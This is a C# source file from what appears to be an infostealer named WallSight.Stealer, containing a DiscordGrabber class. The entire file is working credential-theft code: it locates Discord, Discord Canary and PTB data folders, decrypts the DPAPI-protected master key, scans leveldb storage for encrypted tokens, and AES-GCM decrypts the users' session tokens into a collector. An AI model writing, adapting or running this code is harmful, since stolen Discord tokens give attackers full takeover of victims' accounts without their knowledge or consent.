using System.Security.Cryptography;
using System.Text;
using System.Text.Json;
using static WallSight.Stealer.Utils.Base64Util;
using static WallSight.Stealer.Utils.FindPatternUtil;

namespace WallSight.Stealer.Core;

public static class DiscordGrabber
{
    public static void Extract()
    {
        string appData = Environment.GetFolderPath(Environment.SpecialFolder.ApplicationData);
        string[] clients = ["discord", "discordcanary", "discordptb"];

        foreach (var client in clients)
        {
            string localStatePath = Path.Combine(appData, client, "Local State");
            if (!File.Exists(localStatePath))
                continue;

            string json;
            try
            {
                json = File.ReadAllText(localStatePath);
            }
            catch (UnauthorizedAccessException)
            {
                continue;
            }
            catch (IOException)
            {
                continue;
            }

            using JsonDocument doc = JsonDocument.Parse(json);
            string? encryptedKeyB64 = doc
                .RootElement.GetProperty("os_crypt")
                .GetProperty("encrypted_key")
                .GetString();

            if (encryptedKeyB64 == null)
            {
                Collector.DiscordErrors.Add(
                    $"[CLIENT: {client}] Encrypted Master key in base64 is null"
                );
                continue;
            }

            byte[] encryptedKey = Convert.FromBase64String(encryptedKeyB64);
            byte[] keyData = new byte[encryptedKey.Length - 5];
            Array.Copy(encryptedKey, 5, keyData, 0, keyData.Length);
            byte[] masterKey = ProtectedData.Unprotect(
                keyData,
                null,
                DataProtectionScope.CurrentUser
            );

            if (masterKey.Length != 32)
            {
                Collector.DiscordErrors.Add(
                    $"[CLIENT: {client}] Decrypted Master key length doesn't equal to 32"
                );
                continue;
            }

            string levelDbPath = Path.Combine(appData, client, "Local Storage", "leveldb");
            if (!Directory.Exists(levelDbPath))
            {
                Collector.DiscordErrors.Add($"[CLIENT: {client}] Directory leveldb doesn't exist");
                continue;
            }

            IEnumerable<string> files;
            try
            {
                files = Directory
                    .GetFiles(levelDbPath, "*.ldb")
                    .Concat(Directory.GetFiles(levelDbPath, "*.log"))
                    .ToArray();
            }
            catch (UnauthorizedAccessException)
            {
                continue;
            }
            catch (IOException)
            {
                continue;
            }

            foreach (string file in files)
            {
                byte[] content;

                try
                {
                    // FileShare.ReadWrite — читаем даже если Discord держит файл открытым
                    using var fs = new FileStream(
                        file,
                        FileMode.Open,
                        FileAccess.Read,
                        FileShare.ReadWrite
                    );
                    using var ms = new MemoryStream();
                    fs.CopyTo(ms);
                    content = ms.ToArray();
                }
                catch (UnauthorizedAccessException)
                {
                    continue;
                }
                catch (IOException)
                {
                    continue;
                }

                string prefix = "dQw4w9WgXcQ:";
                byte[] prefixBytes = Encoding.UTF8.GetBytes(prefix);
                int index = IndexOf(content, prefixBytes);
                if (index == -1)
                    continue;

                int start = index + prefixBytes.Length;
                int end = start;
                while (end < content.Length && IsBase64Char(content[end]))
                    end++;

                if (end - start < 10)
                    continue;

                string encryptedPart = Encoding.UTF8.GetString(content, start, end - start);

                byte[] encryptedBytes;
                try
                {
                    encryptedBytes = Convert.FromBase64String(encryptedPart);
                }
                catch (FormatException)
                {
                    continue;
                }

                if (encryptedBytes.Length < 3 + 12 + 16)
                    continue;

                string version = Encoding.ASCII.GetString(encryptedBytes, 0, 3);
                if (version != "v10" && version != "v11")
                    continue;

                int offset = 3;
                byte[] iv = new byte[12];
                byte[] ciphertextWithTag = new byte[encryptedBytes.Length - offset - 12];
                Array.Copy(encryptedBytes, offset, iv, 0, 12);
                Array.Copy(
                    encryptedBytes,
                    offset + 12,
                    ciphertextWithTag,
                    0,
                    ciphertextWithTag.Length
                );

                byte[] decrypted = new byte[ciphertextWithTag.Length - 16];
                try
                {
                    using var aes = new AesGcm(masterKey, 16);
                    aes.Decrypt(
                        iv,
                        ciphertextWithTag.AsSpan(0, ciphertextWithTag.Length - 16),
                        ciphertextWithTag.AsSpan(ciphertextWithTag.Length - 16),
                        decrypted
                    );
                }
                catch (AuthenticationTagMismatchException)
                {
                    continue;
                }

                string token = Encoding.UTF8.GetString(decrypted);
                if (!Collector.DiscordTokens.Contains(token))
                    Collector.DiscordTokens.Add(token);
            }
        }
    }
}
